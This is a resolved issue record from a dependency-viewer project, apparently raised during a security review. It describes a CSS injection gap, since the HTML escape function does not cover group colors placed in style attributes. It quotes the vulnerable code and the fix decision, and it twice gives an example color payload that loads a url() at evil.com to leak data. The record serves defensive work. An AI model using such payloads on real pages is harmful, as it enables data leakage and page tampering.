---
id: ISS-205
type: issue
title: esc() does not prevent CSS injection through group colors
status: resolved
created: 2026-12-28
updated: 2026-12-29
sources: []
related: ["[[BB-013-viewer]]", "[[CC-004-names-from-scanned-code-are-untrusted]]", "[[CC-010-threat-model]]", "[[QR-007-names-from-scanned-code-cannot-inject-markup]]"]
tags: [issue]
severity: minor
kind: gap
category: requirements
raised-by: agent
owner: "[[STK-004-maintainer]]"
resolved: 2026-12-29
---

# esc() does not prevent CSS injection through group colors

**What's unresolved.** The viewer's `esc()` function escapes `&`, `<`, `>` and `"` but nothing that
is special in CSS. Group colors from an imported views file are interpolated into `style` attributes
(e.g. `style="--gc:${esc(n.color)}"`). A color value like
`red; background-image: url(https://evil.com/leak?c=` injects arbitrary CSS. Should group colors be
validated against a strict format?

**Affects.** [[BB-013-viewer]], [[CC-004-names-from-scanned-code-are-untrusted]],
[[CC-010-threat-model]], [[QR-007-names-from-scanned-code-cannot-inject-markup]].

**Context / evidence.** Found on 2026-12-28 during a security review at commit `f620853`.

In [`viewer/20-data.js:23`](https://github.com/flbaue/depviewer/blob/f620853948137252c2e8fd8532d06b908f80d900/viewer/20-data.js#L23):

```javascript
const esc = s => String(s).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
```

Group colors are used in style attributes in several places, e.g.
[`viewer/32-rows.js:53`](https://github.com/flbaue/depviewer/blob/f620853948137252c2e8fd8532d06b908f80d900/viewer/32-rows.js#L53):

```javascript
const rails = n => n.anc.filter(a => a.k === 'group').map((g, i) =>
  `<i class="rail" style="--gc:${esc(g.color)};left:${i * 6}px" aria-hidden="true"></i>`).join('');
```

`esc()` does not neutralise `;`, `url(`, or other CSS tokens. A views file imported via
`⋯ › Import views…` with `"color": "red; background-image: url(https://evil.com/?c="` would inject
the CSS. The standalone viewer HTML has **no CSP** — the policy is set only by the edit server
(`internal/edit/server.go`), so external CSS resource requests are not blocked in the normal
standalone flow.

**Options.**
1. Validate group colors against `^#[0-9a-fA-F]{6}$` when loading views and when creating groups.
   (Recommended: colors are always hex in practice; strict validation kills the injection.)
2. Sanitise the color by stripping everything except `#[0-9a-fA-F]` characters.
3. Accept the risk; rely on CSP to limit impact.

**Resolution.** Decided and applied on 2026-12-29, differently from the options: a strict hex format would
turn valid colours such as `teal` black, and `schema/architecture.schema.json` allows any CSS colour.
`safeColor()` in `viewer/32-rows.js` lets the browser parse the value and uses the colour it writes
back. Anything else shows as transparent, also colours that depend on the page: `var()` and
`light-dark()`. `currentColor` shows as black. The severity went from major to minor: a crafted colour
could load a URL or cover the page, but ran no script. Tests in `test/ui/untrusted-files.spec.js`.
